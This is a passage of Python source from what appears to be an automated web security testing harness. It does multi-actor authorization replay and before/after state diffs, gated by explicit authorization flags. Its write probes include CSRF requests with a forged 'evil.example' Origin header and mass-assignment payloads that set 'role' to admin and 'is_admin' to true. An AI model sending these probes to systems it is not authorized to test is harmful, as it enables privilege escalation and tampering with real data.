                "多身份对照重放实际身份（%s）与固定预期身份（%s）不一致，已拒绝归因" % (used_id, picked_id),
                actor_id=used_id, error_code="identity_mismatch",
                status_code=getattr(new_resp, "status_code", None),
                body_text=(getattr(new_resp, "text", None) or ""),
                ev_ref=new_ref, ev_refs=[r for r in dict.fromkeys((bare_ref, new_ref)) if r],
                log_path=new_lp, audit_line=new_ln,
            )
        contrast_id = used_id
        contrast_resp = new_resp
        contrast_ref = new_ref
        contrast_ln, contrast_lp = new_ln, new_lp

    # 有独立参考身份 actor_a 时采集对照响应以输出 A / B / 匿名三方 diff 摘要
    ref_actor_side = None
    ref_actor_ref = ""
    if ref_actor_id and ref_actor_id != contrast_id and ref_actor_id in sessions:
        prev_id_ref = tools.identity_snapshot()[1]
        if _patched_task_sessions and isinstance(task_auth, dict):
            task_auth["sessions"] = dict(sessions)
        try:
            tools.set_identity(ref_actor_id, sessions=sessions)
            try:
                ref_resp = req_fn("GET", replay_url, identity=ref_actor_id, timeout=10, allow_redirects=False)
            except TypeError:
                ref_resp = req_fn("GET", replay_url, timeout=10, allow_redirects=False)
            ref_actual = getattr(ref_resp, "identity_used", None)
            if isinstance(ref_actual, str) and ref_actual.strip() == ref_actor_id:
                r_ref, _rln, _rlp = audit_fn(
                    rundir, method="GET", url=replay_url, status=ref_resp.status_code,
                    body=ref_resp.text or "", identity=ref_actor_id, source="multi_actor_replay",
                    extra={"phase": "reference_actor_replay"},
                )
                if isinstance(r_ref, str) and r_ref.strip():
                    ref_actor_ref = r_ref.strip()
                    ra_meta = _actor_dict(ref_actor_id, runtime, origin=ep_origin)
                    ref_actor_side = {
                        "identity": ref_actor_id,
                        "role": ra_meta.get("role"),
                        "team": ra_meta.get("team"),
                        "status": ref_resp.status_code,
                        "body_len": len(ref_resp.text or ""),
                        "body_preview": (ref_resp.text or "")[:160],
                        "evidence_ref": ref_actor_ref,
                    }
        except Exception:                                         # noqa: BLE001
            ref_actor_side = None
        finally:
            if _patched_task_sessions and isinstance(task_auth, dict):
                task_auth["sessions"] = _orig_task_sessions
            if orig_id and orig_id in sessions:
                tools.set_identity(orig_id, sessions=sessions)
            elif prev_id_ref and prev_id_ref in sessions:
                tools.set_identity(prev_id_ref, sessions=sessions)
            else:
                tools.set_identity("anonymous")

    b_meta = _actor_dict(contrast_id, runtime, origin=ep_origin) if contrast_id != "anonymous" else {}
    three_way_diff = authz_queue.summarize_three_way_diff(
        ref_actor_side,
        {
            "identity": contrast_id,
            "role": b_meta.get("role"),
            "team": b_meta.get("team"),
            "status": contrast_resp.status_code,
            "body_len": len(contrast_resp.text or ""),
            "body_preview": (contrast_resp.text or "")[:160],
            "evidence_ref": contrast_ref,
        } if contrast_id != "anonymous" else None,
        {
            "identity": "anonymous",
            "status": bare.status_code,
            "body_len": len(bare.text or ""),
            "body_preview": (bare.text or "")[:160],
            "evidence_ref": bare_ref,
        },
    )

    bare_req_hdrs = _lower_headers(getattr(getattr(bare, "request", None), "headers", None) or {})
    contrast_req_hdrs = _lower_headers(getattr(getattr(contrast_resp, "request", None), "headers", None) or {})
    eff_req_url = replay_url if contrast_id != "anonymous" else endpoint
    ctx = _build_ctx(
        task, actor_id=contrast_id, req_method="GET", req_url=eff_req_url, resp=contrast_resp,
        baseline={
            "actor": "anonymous", "url": eff_req_url, "method": "GET", "status": bare.status_code,
            "request_headers": bare_req_hdrs, "headers": _lower_headers(bare.headers),
            "body": bare.text or "",
        },
        contrast={
            "actor": contrast_id, "url": eff_req_url, "method": "GET", "status": contrast_resp.status_code,
            "request_headers": contrast_req_hdrs, "headers": _lower_headers(contrast_resp.headers),
            "body": contrast_resp.text or "",
        },
        runtime=runtime,
        extra=_own_extra(),
    )
    verdict = evidence_assert.assess_evidence(
        kind, contrast_resp.text or "", json.dumps({"method": "GET", "url": eff_req_url}),
        contrast_resp.status_code, "", context=ctx,
        proposition={"principal": contrast_id, "action": "GET", "resource": endpoint},
    )
    verdict = _pin_task_resource(verdict, endpoint)
    # 若底层实际执行身份与预期切换身份不一致，严禁借错误身份产出任何正向（T2/T3）结论；
    # 仅允许非正向（explained/T1）按实际身份如实记账，正向结论一律 fail-closed 拒判。
    if picked_id and contrast_id != picked_id and verdict.get("tier") in (
        evidence_assert.TIER_T2, evidence_assert.TIER_T3
    ):
        return _record_replay_failure(
            "多身份对照重放实际身份（%s）与预期切换身份（%s）不一致，拒绝以非预期身份产出线索或确认结论"
            % (contrast_id, picked_id),
            actor_id=contrast_id, error_code="identity_mismatch",
            status_code=getattr(contrast_resp, "status_code", None),
            body_text=(getattr(contrast_resp, "text", None) or ""),
            ev_ref=contrast_ref or bare_ref,
            ev_refs=[r for r in dict.fromkeys((bare_ref, contrast_ref)) if r],
            log_path=contrast_lp, audit_line=contrast_ln,
        )
    passed = bool(verdict.get("passed"))
    reason = str(verdict.get("reason") or "")
    ev_refs = [r for r in dict.fromkeys((bare_ref, ref_actor_ref, contrast_ref)) if r]
    att = _build_att(
        contrast_resp.status_code, contrast_resp.text or "", passed, reason,
        actor_id=contrast_id, req_url=eff_req_url,
    )
    att.update(_verdict_attempt_fields(verdict))
    att["three_way_diff"] = three_way_diff
    attach_att(att, ev_ref=contrast_ref or bare_ref, ev_refs=ev_refs, log_path=contrast_lp, audit_line=contrast_ln)
    if not passed:
        # 先构造并校验 T2 finding 完整性，成功后再提交关联 T2 attempt；
        # 异常时隔离记录 not_evaluated 审计，避免孤立 T2 attempt。
        wants_t2 = (
            verdict.get("tier") == evidence_assert.TIER_T2
            and _emit_t2_enabled()
            and bool(task.get("task_id"))
        )
        if wants_t2:
            try:
                fnd = _t2_finding_for(
                    task, verdict, attack=attack, endpoint=endpoint, method="GET",
                    reason=reason, evidence_ref=contrast_ref or bare_ref,
                    evidence_refs=ev_refs, body=contrast_resp.text or "",
                    source="harness:multi_actor_replay",
                )
            except Exception as exc:                              # noqa: BLE001
                return _record_replay_failure(
                    "T2 finding 构造异常：%s" % type(exc).__name__,
                    actor_id=contrast_id, error_code="t2_finding_builder_error",
                    status_code=contrast_resp.status_code,
                    body_text=(contrast_resp.text or ""),
                    ev_ref=contrast_ref or bare_ref, ev_refs=ev_refs,
                    log_path=contrast_lp, audit_line=contrast_ln,
                )
            if not _is_valid_finding(fnd):
                return _record_replay_failure(
                    "T2 finding 构造结果无效（缺少 task_id 或 title），已拒绝提交孤立 T2",
                    actor_id=contrast_id, error_code="invalid_t2_finding",
                    status_code=contrast_resp.status_code,
                    body_text=(contrast_resp.text or ""),
                    ev_ref=contrast_ref or bare_ref, ev_refs=ev_refs,
                    log_path=contrast_lp, audit_line=contrast_ln,
                )
            fnd["request"] = {"method": "GET", "url": eff_req_url, "body": None}
            fnd["three_way_diff"] = three_way_diff
            _project_assert_fields(att, fnd)
            _append_attempt(att, attempts_out)
            return fnd
        _append_attempt(att, attempts_out)
        return None
    _rec_for_outputs = {
        "result_head": json.dumps({"body_head": (contrast_resp.text or "")[:600]}, ensure_ascii=False),
        "evidence_body": "",
    }
    _out_ref = contrast_ref or bare_ref or ""
    return _commit_confirmed_finding(
        task, [att], attempts_out, attack=attack, endpoint=endpoint, method="GET",
        title=f"{attack}：{endpoint}（{reason[:80]}）", model_evidence=(contrast_resp.text or ""),
        request={"method": "GET", "url": eff_req_url, "body": None},
        response_short=(contrast_resp.text or ""), evidence_ref=contrast_ref or bare_ref, evidence_refs=ev_refs,
        source="harness:multi_actor_replay", reason=reason, verdict=verdict,
        outputs_dict=(outputs.extract_from_record(_rec_for_outputs, _out_ref) if _out_ref else {}),
        extra_fields={"three_way_diff": three_way_diff},
    )


# 原语 2：写前 / 写 / 重放 / 写后通用状态快照差分
_ASSERT_DISABLED = ("state_change_disabled", "state_change 断言已由配置停用（FX_ASSERT_STATE_CHANGE=0）")
_PROBE_DISABLED = (
    "state_change_probe_disabled",
    "state_change 主动写探针默认关闭（需显式设置 FX_ALLOW_STATE_CHANGE_PROBE=1 启用）",
)
_WRITE_UNAUTHORIZED = (
    "state_change_write_not_authorized",
    "state_change 主动写探针缺少逐任务显式授权（allow_state_mutation=True），写前拒绝执行",
)
_FIXTURE_UNRESETTABLE = (
    "state_change_fixture_not_resettable",
    "state_change 主动写探针未在任务中声明可复位夹具（resettable_fixture=True），写前拒绝执行",
)
SNAPSHOT_MISMATCH = (
    "state_change_pre_snapshot_mismatch",
    "state_change 缓存写前快照与当前任务 task_id、主体或目标对象 URL 不匹配，写前拒绝执行",
)
STATE_CHANGE_GATE_REASONS = frozenset(code for code, _ in (
    _ASSERT_DISABLED, _PROBE_DISABLED, _WRITE_UNAUTHORIZED, _FIXTURE_UNRESETTABLE, SNAPSHOT_MISMATCH,
))


def resolve_state_probe_allowed(allow_probe=None, *, default=False) -> bool:
    """单一真相源：解析 FX_ALLOW_STATE_CHANGE_PROBE 与显式 allow_probe 参数。"""
    env_probe = os.environ.get("FX_ALLOW_STATE_CHANGE_PROBE")
    if env_probe == "0":
        return False
    if allow_probe is not None:
        return bool(allow_probe)
    if env_probe == "1":
        return True
    return bool(default)


def state_change_write_gate_error(task, *, allow_probe=None):
    """返回主动写门禁的 (错误码, 原因)，通过或不适用时返回 (None, None)。"""
    if not isinstance(task, dict) or str(task.get("attack") or "").strip().lower() != "state_change":
        return None, None
    if os.environ.get("FX_ASSERT_STATE_CHANGE", "1") == "0":
        return _ASSERT_DISABLED
    if not resolve_state_probe_allowed(allow_probe):
        return _PROBE_DISABLED
    if task.get("allow_state_mutation") is not True:
        return _WRITE_UNAUTHORIZED
    if task.get("resettable_fixture") is not True:
        return _FIXTURE_UNRESETTABLE
    return None, None


def gate_skip_attempt(make_attempt, task, code, why, *, source, **identity):
    attempt = make_attempt(
        task, str(task.get("method") or "POST").upper(), str(task.get("endpoint") or ""),
        "", None, "", False, why, source=source, **identity,
    )
    attempt.update(assert_error=code, skip_reason=code, stop_reason=code,
                   assert_state="not_evaluated", assert_tier=None)
    return attempt


def allowed_readback_urls(task, endpoint=None):
    """单一真相源：计算任务允许的状态回读 URL 集合，返回 (urls, has_explicit)。
    统一委托 contracts.resolve_explicit_readback_urls 解析 readback_url/read_url/read_page/state_url 与 support_endpoints；
    仅当未显式配置任何有效同源回读/support 端点时，才回退到推断父路径与动作端点本身。
    """
    t = task if isinstance(task, dict) else {}
    ep = str(endpoint if endpoint is not None else (t.get("endpoint") or "")).strip()
    explicit_raw, _from_rb = contracts.resolve_explicit_readback_urls(t, ep)
    if explicit_raw:
        out = []
        for u in explicit_raw:
            nu = tools.normalize_url(u)
            if nu not in out:
                out.append(nu)
        return out, True

    fallback = []
    inferred = _infer_readback_url(t, ep)
    if inferred and not contracts.has_placeholders(inferred):
        norm_inf = tools.normalize_url(inferred)
        if norm_inf not in fallback:
            fallback.append(norm_inf)
    if ep and not contracts.has_placeholders(ep):
        norm_ep = tools.normalize_url(ep)
        if norm_ep not in fallback:
            fallback.append(norm_ep)
    return fallback, False


def is_bound_state_before(task, pre_snap, task_auth=None):
    """单一真相源：严格核验缓存写前快照与当前任务 task_id、主体 identity、目标回读 URL 绑定一致。
    任一维度缺失、非法类型或不匹配一律 fail-closed 返回 False。
    """
    if not isinstance(task, dict) or not isinstance(pre_snap, dict):
        return False
    cur_tid = task.get("task_id")
    pre_tid = pre_snap.get("task_id")
    if not (isinstance(cur_tid, str) and cur_tid.strip() and isinstance(pre_tid, str) and pre_tid.strip()):
        return False
    if pre_tid != cur_tid:
        return False
    ta = task_auth if isinstance(task_auth, dict) else {}
    exp_raw = ta.get("identity_id")
    expected_actor = exp_raw.strip() if isinstance(exp_raw, str) else ""
    # 严格要求快照自身显式携带 identity 字段（绝不用 identity_used 替代缺失的 identity）；
    # 若快照同时携带 identity_used 键（即使值为 None/空串/非字符串），亦必须为与 expected_actor 一致的非空字符串。
    pre_raw = pre_snap.get("identity")
    pre_actor = pre_raw.strip() if isinstance(pre_raw, str) else ""
    if not (expected_actor and pre_actor and pre_actor == expected_actor):
        return False
    if "identity_used" in pre_snap:
        iu_raw = pre_snap.get("identity_used")
        if not (isinstance(iu_raw, str) and iu_raw.strip() == expected_actor):
            return False
    pre_url_raw = pre_snap.get("url")
    pre_url = pre_url_raw.strip() if isinstance(pre_url_raw, str) else ""
    if not pre_url or contracts.has_placeholders(pre_url):
        return False
    endpoint = str(task.get("endpoint") or "")
    allowed_urls, _has_explicit = allowed_readback_urls(task, endpoint)
    if allowed_urls:
        pre_key = contracts._slot_asserts.comparable_request_key(pre_url)
        if pre_key is None:
            return False
        return any(
            contracts._slot_asserts.comparable_request_key(u) == pre_key
            for u in allowed_urls
        )
    if not endpoint:
        return False
    if not contracts.is_target_for_task(
        task, contracts.endpoint_check(pre_url, endpoint), method="GET", check_task_method=False,
    ):
        return False
    try:
        ep_q = urllib.parse.urlsplit(endpoint).query
        pre_q = urllib.parse.urlsplit(pre_url).query
    except ValueError:
        return False
    if ep_q:
        return contracts._query_matches_fixed(ep_q, pre_q)
    return pre_q == ""


def run_state_snapshot_diff(task, attempts, runtime, *, attempts_out=None):
    attack = str(task.get("attack") or "").strip().lower()
    endpoint = str(task.get("endpoint") or "")
    method = str(task.get("method") or "POST").upper()
    rundir = runtime.get("rundir")
    req_fn = runtime["request_fn"]
    audit_fn = runtime["audit_fn"]
    mk_att = runtime["harness_attempt_fn"]
    attach_att = runtime["attach_audit_fn"]
    read_state_fn = runtime["read_state_fn"]

    def _record_pre_skip(skip_code, why_text):
        if attempts_out is None:
            return
        attempt = gate_skip_attempt(mk_att, task, skip_code, why_text, source=f"{attack}_diff_skipped")
        _append_attempt(attempt, attempts_out)

    if not endpoint:
        return None
    code, why = state_change_write_gate_error(task)
    if code:
        _record_pre_skip(code, why)
        return None
    if any((a.get("stop_reason") == "async_accepted_unsettled" or a.get("obs_tag") == "async_accepted_unsettled")
           for a in (attempts or ())):
        return None

    # state_change 写前核验不变量完整契约（kind/path/forbid/from/to），不合格时零写退出并留审计。
    _sc_inv_pre = task.get("invariant") or task.get("invariant_spec")
    if attack == "state_change":
        _sc_inv_kinds = (
            "field_unchanged", "field_not", "count_unchanged", "idempotent_repeat",
            "owner_unchanged", "transition_forbidden", "owner_must_differ",
            "status_transition_or_repeat", "generic_state_diff",
        )
        if not (isinstance(_sc_inv_pre, dict) and _sc_inv_pre.get("kind") in _sc_inv_kinds):
            _record_pre_skip("state_change_invalid_invariant", "state_change 缺少合法 invariant.kind，写前拒绝执行")
            return None
        _inv_kind_pre = _sc_inv_pre["kind"]
        _inv_path_pre = _sc_inv_pre.get("path")
        if _inv_kind_pre in ("status_transition_or_repeat", "generic_state_diff"):
            if _inv_path_pre is not None and (
                not isinstance(_inv_path_pre, str)
                or (_inv_path_pre and not _inv_path_pre.startswith("/"))
            ):
                _record_pre_skip("state_change_invalid_invariant", "state_change 的 invariant.path 非合法 JSON Pointer，写前拒绝执行")
                return None
        else:
            if not isinstance(_inv_path_pre, str) or (_inv_path_pre and not _inv_path_pre.startswith("/")):
                _record_pre_skip("state_change_invalid_invariant", "state_change 的 invariant.path 非合法 JSON Pointer，写前拒绝执行")
                return None
        if _inv_kind_pre == "field_not" and "forbid" not in _sc_inv_pre:
            _record_pre_skip("state_change_invalid_invariant", "field_not 缺少 forbid 声明，写前拒绝执行")
            return None
        if _inv_kind_pre == "transition_forbidden" and ("from" not in _sc_inv_pre or "to" not in _sc_inv_pre):
            _record_pre_skip("state_change_invalid_invariant", "transition_forbidden 缺少 from/to 声明，写前拒绝执行")
            return None

    pre_snap = runtime.get("state_before")
    rb_url = _infer_readback_url(task, endpoint)
    before_body, before_status, before_ref = "", None, ""
    pre_pages = {}
    if attack == "state_change":
        exclude_action = False
    elif attack == "mass_assignment" and not _DESTRUCTIVE_ACTION_PATH_RE.search(
        urllib.parse.unquote(contracts.url_path(endpoint))
    ):
        exclude_action = False
    else:
        exclude_action = _action_readback_excluded(task, endpoint)
    if pre_snap is not None and attack == "state_change":
        if not is_bound_state_before(task, pre_snap, runtime.get("task_auth")):
            _record_pre_skip(*SNAPSHOT_MISMATCH)
            return None
        if pre_snap.get("url"):
            rb_url = str(pre_snap.get("url"))
        before_body = str(pre_snap.get("body") or "")
        before_status = pre_snap.get("status")
        before_ref = str(pre_snap.get("audit_ref") or "")
    elif isinstance(pre_snap, dict) and pre_snap.get("body") and not attempts:
        if pre_snap.get("url"):
            rb_url = str(pre_snap.get("url"))
        before_body = str(pre_snap.get("body") or "")
        before_status = pre_snap.get("status")
        before_ref = str(pre_snap.get("audit_ref") or "")
        if rb_url:
            pre_pages[rb_url] = {"url": rb_url, "body": before_body,
                                 "status": before_status, "ref": before_ref,
                                 "content_type": ""}
    if attack != "state_change":
        action_base = endpoint.split("?", 1)[0].rstrip("/")
        pre_urls = [
            u for u in discover_readback_candidates(task, endpoint, runtime=runtime)
            if u not in pre_pages
            and not (exclude_action
                     and str(u).split("?", 1)[0].rstrip("/") == action_base)
        ][:5]
        extra_pre = _read_readback_pages(
            req_fn, audit_fn, rundir, pre_urls, f"{attack}_pre_snapshot", limit=5)
        pre_pages.update(extra_pre)
        if not before_body:
            chosen = next(
                (p for p in pre_pages.values()
                 if isinstance(p.get("status"), int) and 200 <= p["status"] < 300
                 and str(p.get("body") or "").strip()),
                None,
            )
            if chosen is not None:
                rb_url = chosen["url"]
                before_body, before_status = chosen["body"], chosen["status"]
                before_ref = chosen.get("ref") or ""
    elif not before_body and rb_url:
        try:
            before_body, before_status, before_ref, _blp, _bln = read_state_fn(rundir, rb_url)
        except Exception:                                         # noqa: BLE001
            before_body, before_status, before_ref = "", None, ""
        if attack != "state_change" and not before_body:
            before_body, before_status, before_ref, _before_ct = _read_snapshot_text(
                req_fn, audit_fn, rundir, rb_url, f"{attack}_pre_snapshot"
            )

    # state_change 写前须取得 2xx 合法 JSON 初始快照且包含不变量指向字段，否则不发写请求。
    if attack == "state_change":
        if not (isinstance(before_status, int) and not isinstance(before_status, bool) and 200 <= before_status < 300):
            _record_pre_skip(
                "state_change_pre_snapshot_missing_status" if before_status is None else "state_change_pre_snapshot_non_2xx",
                "state_change 写前快照缺少显式 2xx 状态码（status=%r），写前拒绝执行" % (before_status,),
            )
            return None
        if not (isinstance(before_body, str) and before_body.strip()):
            _record_pre_skip("state_change_pre_snapshot_empty", "state_change 写前快照正文为空，写前拒绝执行")
            return None
        try:
            _before_parsed = json.loads(before_body, parse_constant=contracts._slot_asserts._reject_json_constant)
        except (TypeError, ValueError, RecursionError):
            _record_pre_skip("state_change_pre_snapshot_invalid_json", "state_change 写前快照非合法 JSON，写前拒绝执行")
            return None
        if _sc_inv_pre.get("kind") in ("status_transition_or_repeat", "generic_state_diff"):
            if not isinstance(_before_parsed, (dict, list)):
                _record_pre_skip("state_change_pre_snapshot_invalid_json", "state_change 写前快照顶层须为 JSON 对象或数组，写前拒绝执行")
                return None
            _eff_pre_path = _sc_inv_pre.get("path") or ""
        else:
            _eff_pre_path = _sc_inv_pre.get("path")
        try:
            _pre_target_val = evidence_assert._json_pointer(_before_parsed, _eff_pre_path)
        except ValueError:
            _record_pre_skip("state_change_invalid_invariant", "state_change 写前快照缺少 invariant.path 目标字段，写前拒绝执行")
            return None
        if _sc_inv_pre.get("kind") in ("count_unchanged", "idempotent_repeat") and not isinstance(_pre_target_val, list):
            _record_pre_skip("state_change_invalid_invariant", "计数不变量指向的写前字段不是数组，写前拒绝执行")
            return None

    rc = task.get("request_contract") if isinstance(task.get("request_contract"), dict) else {}
    _obs_q, obs_b, obs_enc = _observed_2xx_attempt_params(attempts, endpoint, method) if attack != "state_change" else ([], [], "")
    if obs_enc and isinstance(task, dict) and not rc.get("content_type"):
        task = dict(task, _obs_encoding=obs_enc)
    b_params = list(dict.fromkeys(
        contracts.sanitize_param_names(rc.get("body_params") or ()) + list(obs_b)
    ))
    if attack == "csrf":
        _csrf_nonce = uuid.uuid4().hex[:8]
        payload_dict = {
            k: (f"parallax_{_csrf_nonce}@example.org" if "mail" in k.lower() else f"parallax_{_csrf_nonce}")
            for k in b_params[:4]
        }
    else:
        payload_dict = {k: "test" for k in b_params[:4]}
    req_headers = {}
    if attack == "mass_assignment":
        ma_role = "admin"
        _ep_orig_ma = contracts.url_origin(endpoint)
        if rundir and _ep_orig_ma:
            try:
                _bb_ma = state.get_origin_blackboard(rundir, _ep_orig_ma)
                for _cand_r in (_bb_ma.get("role_enums") or ()):
                    if (
                        isinstance(_cand_r, str)
                        and _cand_r.strip()
                        and _cand_r.strip().lower() not in _LOW_PRIV_ROLE_ENUMS
                    ):
                        ma_role = _cand_r.strip()
                        break
            except Exception:                                     # noqa: BLE001
                ma_role = "admin"
        payload_dict.update({"role": ma_role, "is_admin": True})
        # D10: 合并读写 Schema 差分发现的特权字段候选（来自同族 GET JSON 观测）
        rw_diffs = task.get("rw_privilege_diff") if isinstance(task.get("rw_privilege_diff"), list) else []
        for _rd in rw_diffs[:4]:
            if isinstance(_rd, dict) and isinstance(_rd.get("field"), str) and _rd["field"].strip() and "inject_value" in _rd:
                payload_dict.setdefault(_rd["field"].strip(), _rd["inject_value"])
        if not rw_diffs and pre_pages:
            try:
                _pre_samples = [
                    p.get("body") if isinstance(p, dict) else p
                    for p in (pre_pages.values() if isinstance(pre_pages, dict) else pre_pages)
                ]
                for _rd in contracts.compute_read_write_privilege_diff(_pre_samples, rc)[:4]:
                    payload_dict.setdefault(_rd["field"], _rd["inject_value"])
            except Exception:                                     # noqa: BLE001
                pass
    elif attack == "csrf":
        req_headers["Origin"] = "https://evil.example"

    req_body_str = json.dumps(payload_dict, ensure_ascii=False)
    send_kw = {"headers": req_headers, "timeout": 10, "allow_redirects": False}
    if attack == "csrf" or (rc.get("content_type") == "application/x-www-form-urlencoded" and attack != "mass_assignment"):
        send_kw["data"] = payload_dict
        req_body_str = urllib.parse.urlencode(payload_dict, doseq=True)
    else:
        send_kw["json"] = payload_dict

    try:
        if attack in ("state_change", "csrf"):
            resp1 = req_fn(method, endpoint, **send_kw)
            used_encoding = ("form" if "data" in send_kw else "json")
        else:
            resp1, used_encoding, req_body_str = _send_write_with_contract(
                req_fn, task, method, endpoint, payload_dict, headers=req_headers)
    except Exception as exc:                                      # noqa: BLE001
        _record_pre_skip("state_change_action_error", "首次状态变更请求异常：%s" % type(exc).__name__)
        return None
    if resp1 is None:
        _record_pre_skip("state_change_action_error", "首次状态变更请求未取得响应")
        return None
    act1_ref, act1_ln, act1_lp = audit_fn(
        rundir, method=method, url=endpoint, request_body=req_body_str,
        status=resp1.status_code, body=resp1.text or "",
        identity=getattr(resp1, "identity_used", None), source=f"{attack}_action",
        extra={"encoding": used_encoding},
    )

    after_body, after_status, after_ref = "", None, ""
    after_ct = ""
    if attack != "state_change":
        best = _pick_write_readback(
            task, endpoint, runtime, pre_pages, resp1, "",
            req_fn=req_fn, audit_fn=audit_fn, rundir=rundir,
            source=f"{attack}_post_snapshot",
            exclude_urls=([endpoint] if exclude_action else None))
        if best is not None:
            rb_url = best["url"]
            before_body = best["before"]
            before_status = best.get("before_status")
            before_ref = (pre_pages.get(rb_url) or {}).get("ref") or ""
            after_body = best["after"]
            after_status = best["after_status"]
            after_ref = best.get("after_ref") or ""
            after_ct = best["content_type"]
        else:
            # 未检出实质变化时仍保留首个 2xx 回读页，供 CSRF/状态断言判断"缺变化"而非"缺快照"。
            for url, page in pre_pages.items():
                if (exclude_action
                        and url.split("?", 1)[0].rstrip("/")
                        == endpoint.split("?", 1)[0].rstrip("/")):
                    continue
                body, st, ref, ct = _read_snapshot_text(
                    req_fn, audit_fn, rundir, url, f"{attack}_post_snapshot")
                if isinstance(st, int) and 200 <= st < 300:
                    rb_url, after_body, after_status = url, body, st
                    after_ref, after_ct = ref, ct
                    break
    else:
        if rb_url:
            try:
                after_body, after_status, after_ref, _alp, _aln = read_state_fn(rundir, rb_url)
            except Exception:                                     # noqa: BLE001
                pass
            if not after_body:
                after_body, after_status, after_ref, after_ct = _read_snapshot_text(
                    req_fn, audit_fn, rundir, rb_url, f"{attack}_post_snapshot")

    inv = task.get("invariant") or task.get("invariant_spec") or {}
    inv_kind = str(inv.get("kind") or "") if isinstance(inv, dict) else ""
    repeat_body, repeat_status, repeat_ref, act2_ref = None, None, "", ""
    repeat_read_status = None
    repeat_error = None
    action_count = 1
    _after_ok = (
        isinstance(after_body, str) and bool(after_body.strip())
        and isinstance(after_status, int) and not isinstance(after_status, bool) and 200 <= after_status < 300
    )
    _after_parsed = None
    if _after_ok:
        try:
            _after_parsed = json.loads(after_body, parse_constant=contracts._slot_asserts._reject_json_constant)
        except (TypeError, ValueError, RecursionError):
            _after_ok = False
    if attack == "state_change" and _after_ok and isinstance(inv, dict):
        # 写后读回除 2xx 与合法 JSON 外，还必须包含 invariant.path 指向字段（计数类须为数组）才允许触发第二次重复写
        _eff_after_path = (
            (inv.get("path") or "")
            if inv_kind in ("status_transition_or_repeat", "generic_state_diff")
            else inv.get("path")
        )
        if inv_kind in ("status_transition_or_repeat", "generic_state_diff") and not isinstance(_after_parsed, (dict, list)):
            _after_ok = False
        else:
            try:
                _after_target_val = evidence_assert._json_pointer(_after_parsed, _eff_after_path)
                if inv_kind in ("count_unchanged", "idempotent_repeat") and not isinstance(_after_target_val, list):
                    _after_ok = False
            except ValueError:
                _after_ok = False
    if attack == "state_change" and not _after_ok:
        # 失败或缺失状态码/目标字段的写后读回正文绝不得作为有效后置快照进入断言或触发第二次写入
        after_body = None
    if (
        attack == "state_change"
        and inv_kind in ("idempotent_repeat", "count_unchanged", "status_transition_or_repeat", "generic_state_diff")
        and 200 <= resp1.status_code < 300
        and _after_ok
    ):
        try:
            resp2 = req_fn(method, endpoint, **send_kw)
            repeat_status = resp2.status_code
            act2_ref, _a2ln, _a2lp = audit_fn(
                rundir, method=method, url=endpoint, request_body=req_body_str,
                status=resp2.status_code, body=resp2.text or "",
                identity=getattr(resp2, "identity_used", None), source=f"{attack}_repeat_action",
            )
            action_count = 2
            if rb_url:
                repeat_body, repeat_read_status, repeat_ref, _r2lp, _r2ln = read_state_fn(rundir, rb_url)
                _rep_read_ok = (
                    isinstance(repeat_body, str) and bool(repeat_body.strip())
                    and isinstance(repeat_read_status, int) and not isinstance(repeat_read_status, bool)
                    and 200 <= repeat_read_status < 300
                )
                if _rep_read_ok:
                    try:
                        json.loads(repeat_body, parse_constant=contracts._slot_asserts._reject_json_constant)
                    except (TypeError, ValueError, RecursionError):
                        _rep_read_ok = False
                if not _rep_read_ok:
                    repeat_body = None
        except Exception as exc:                                  # noqa: BLE001
            repeat_error = "repeat_step_error:%s" % type(exc).__name__

    identity = getattr(resp1, "identity_used", None) or ((runtime.get("task_auth") or {}).get("identity_id")) or "anonymous"
    snapshots = {
        "before": _safe_json_loads(before_body) if before_body else None,
        "after": _safe_json_loads(after_body) if after_body else None,
        "repeat_after": _safe_json_loads(repeat_body) if repeat_body else None,
        "before_raw": before_body,
        "after_raw": after_body,
        "repeat_after_raw": repeat_body,
        "action_count": action_count,
        "readback_url": rb_url if after_body else None,
        "readback_method": "GET" if after_body else None,
    }
    if attack != "state_change" and (before_body or after_body):
        snapshots["write_readback_diff"] = evidence_assert.assess_write_readback_diff(
            before_body, after_body,
            before_status=before_status, after_status=after_status,
            content_type=after_ct,
        )
    ctx = _build_ctx(
        task, actor_id=identity, req_method=method, req_url=endpoint,
        req_headers=req_headers, req_body=req_body_str, resp=resp1,
        snapshots=snapshots, runtime=runtime,
    )
    assert_args = {
        "action_method": method,
        "action_status": resp1.status_code,
        "invariant": inv if isinstance(inv, dict) else {},
        "before_body": before_body,
        "after_body": after_body,
        "repeat_after_body": repeat_body,
        "repeat_action_status": repeat_status,
        "action_count": action_count,
        "identity": {"identity_id": identity},
    }
    verdict = evidence_assert.assess_evidence(
        attack, resp1.text or "", json.dumps(assert_args), resp1.status_code, "", context=ctx,
    )
    passed = bool(verdict.get("passed"))
    reason = str(verdict.get("reason") or "")
    supported = bool(verdict.get("supported"))
    if (
        attack == "csrf"
        and passed
        and supported
        and callable(runtime.get("isolated_request_fn"))
    ):
        iso_fn = runtime["isolated_request_fn"]
        anon_nonce = uuid.uuid4().hex[:8]
        anon_payload = {
            k: (f"parallax_anon_{anon_nonce}@example.org" if "mail" in k.lower() else f"parallax_anon_{anon_nonce}")
            for k in b_params[:4]
        }
        try:
            anon_resp = iso_fn(
                method, endpoint, data=anon_payload,
                headers={"Origin": "https://evil.example"}, timeout=10, allow_redirects=False,
            )
        except Exception:                                         # noqa: BLE001
            anon_resp = None
        if anon_resp is not None:
            anon_st = getattr(anon_resp, "status_code", None)
            anon_txt = getattr(anon_resp, "text", None) or ""
            anon_hdrs = _lower_headers(getattr(anon_resp, "headers", None))
            anon_loc = str(anon_hdrs.get("location") or "").strip()
            audit_fn(
                rundir, method=method, url=endpoint,
                request_body=urllib.parse.urlencode(anon_payload, doseq=True),
                status=anon_st, body=anon_txt[:600],
                identity="anonymous", source="csrf_anon_control",
            )
            anon_is_login_redir = bool(
                isinstance(anon_st, int) and 300 <= anon_st < 400
                and re.search(r"(?:^|/)(?:login|signin|auth)(?:[/?#]|$)", anon_loc, re.I)
            )
            if (
                _is_write_accepted_response(anon_resp, endpoint)
                and not anon_is_login_redir
                and not evidence_assert._LOGIN_FAILURE_BODY_RE.search(anon_txt)
            ):
                why_pub = "匿名无 Cookie 对照请求同样获服务端受理，该接口属公开无鉴权写入口而非会话骑乘（CSRF）"
                verdict = dict(
                    verdict,
                    tier=evidence_assert.TIER_EXPLAINED,
                    passed=False,
                    reason=why_pub,
                    missing=[],
                )
                passed = False
                reason = why_pub
    ev_refs = [r for r in dict.fromkeys((before_ref, act1_ref, after_ref, act2_ref, repeat_ref)) if r]
    att = mk_att(task, method, endpoint, req_body_str, resp1.status_code,
